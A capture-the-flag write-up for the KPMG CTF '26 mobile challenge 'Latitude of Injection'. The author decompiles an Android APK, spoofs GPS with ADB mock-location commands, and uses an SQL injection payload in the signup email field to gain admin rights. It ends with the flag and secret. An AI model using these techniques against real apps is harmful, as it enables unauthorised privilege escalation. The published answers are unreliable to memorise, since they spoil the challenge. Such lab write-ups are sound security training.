---
id: "EX-6633F7"
title: "Latitude of Injection"
date: "2026-10-10"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: mobile
field: mobile
summary: "Android package inspection and database behavior revealed missing isolation between user input and privileged data."
tags: ["android","sqlite","sqli"]
status: ended
draft: false
---


# Latitude of Injection

**Category:** Mobile  
**Files:** `loi_v1.apk` and Web Endpoint  
**Status:** Solved

## 1. Reconnaissance

The challenge provided an Android APK and a website requiring a city and privileged information to retrieve the flag.

I initially inspected the APK using:

```
file loi_v1.apk
exiftool loi_v1.apk
binwalk loi_v1.apk
```

![Pasted image 20261010192740](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010192740.png)
![Pasted image 20261010192755](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010192755.png)
![Pasted image 20261010192808](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010192808.png)

The APK contained multiple DEX files, Android resources, and application assets.

I then opened the APK in JADX to examine the application logic.

Inside `com.ctf.loi`, I found a SQLite database helper called `LocalDbHelper`, which managed a database named `loi_local.db`. It contained a `users` table with the columns:

```
id, name, email, is_admin
```

The `is_admin` column was used to determine administrative privileges.

I also noticed that the application checked the device's location before allowing signup or login.

In JADX, under `Resources → res → values → strings.xml`, I found:

```
<string name="l1">55.7558</string>
<string name="l2">37.6173</string>
<string name="al_r">300000.0</string>
```

These values represented the allowed latitude, longitude, and radius. The coordinates pointed to Moscow, Russia.

Checking `MainActivity.onCreate()` confirmed that these resources were read and used by the application's location functionality.

![Pasted image 20261010194205](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194205.png)

## 2. Bypassing the Location Restriction

Since the app required the device to be within the permitted region, I used ADB to simulate the required GPS coordinates.

After connecting my Android phone through USB debugging and installing the APK, I enabled location services and configured a mock GPS provider.

![Pasted image 20261010193033](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010193033.png)

```
.\adb.exe shell cmd location set-location-enabled true
.\adb.exe shell appops set 2000 android:mock_location allow
.\adb.exe shell cmd location providers add-test-provider gps
.\adb.exe shell cmd location providers set-test-provider-enabled gps true
```

Then I injected the Moscow coordinates:

```
.\adb.exe shell cmd location providers set-test-provider-location gps --location 55.7558,37.6173 --accuracy 5
```

After retrying the location check, the app displayed:

```
Location allowed: Distance: 0m
```

The Signup and Login buttons became accessible.


## 3. SQL Injection

While examining `LocalDbHelper.createUser()` in JADX, I noticed that user input was concatenated directly into an SQL statement instead of using parameterized queries.

The vulnerable query was structured as:

```
INSERT INTO users (name, email, is_admin)
VALUES ('<name>', '<email>', 0);
```

By default, newly registered users were assigned `is_admin = 0`.

![Pasted image 20261010194724](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194724.png)

![Pasted image 20261010194743](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194743.png)

Since the email was directly inserted into the SQL statement, I tested SQL injection through the signup form.

I entered:

**Name:** `loiadmin`

**Email:**

```
admin@local', 1);-- 
```

This modified the resulting SQL statement to:

```
INSERT INTO users (name, email, is_admin)
VALUES ('loiadmin', 'admin@local', 1);-- ', 0);
```

The injected payload closed the email string, set `is_admin` to `1`, and commented out the remaining SQL using `--`.

The signup succeeded, and I logged in using `loiadmin`.

The application opened the Admin Panel.

## 4. Verifying Admin Access

To confirm that the injection worked, I extracted the application's SQLite database using ADB.

```
cmd /c ".\adb.exe exec-out run-as com.ctf.loi cat databases/loi_local.db > loi_local.db"
```

I then inspected the user records using SQLite:

```
.\sqlite3.exe .\loi_local.db "SELECT * FROM users;"
```

Output:

```
1|alice|alice@example.com|0
2|bob|bob@example.com|0
3|loiadmin|admin@local|1
```

This confirmed that the injected account had administrator privileges while the original users did not.

![Pasted image 20261010194333](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194333.png)
## 5. Extracting the Privileged Information

After logging in, the Admin Panel displayed:

```
ckdjN340OXQ3V1dKfmhNZjc3
```

Further inspection of the APK showed this value was stored in the string resource `not_required7`.

The value was Base64-encoded, so I decoded it:
![Pasted image 20261010194848](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194848.png)

![Pasted image 20261010194823](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010194823.png)


Output:

```
rGc7~49t7WWJ~hMf77
```

This gave me the decoded privileged information required by the web endpoint.

## 6. Flag Retrieval

I submitted the following values to the challenge website:

```
City: Moscow
Privileged Info: rGc7~49t7WWJ~hMf77
```

The website accepted the decoded secret and returned the flag.

![Pasted image 20261010191814](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010191814.png)

## Conclusion

The challenge involved bypassing a client-side location restriction and exploiting an SQL injection vulnerability in the Android application's signup functionality.

By spoofing the required GPS coordinates, creating an administrator account through SQL injection, and Base64-decoding the privileged information exposed in the Admin Panel, I obtained the secret needed to retrieve the flag from the web endpoint.

KPMG_CTF{jpiB--Q1071njzxvcLM58PU-XQtj6wLHBpcoH3Jj7Qo}

city - **Moscow**
privileged info - **rGc7~49t7WWJ~hMf77**


![Pasted image 20261010193009](/experiments/vault-kpmg-mobile-latitude/Pasted%20image%2020261010193009.png)


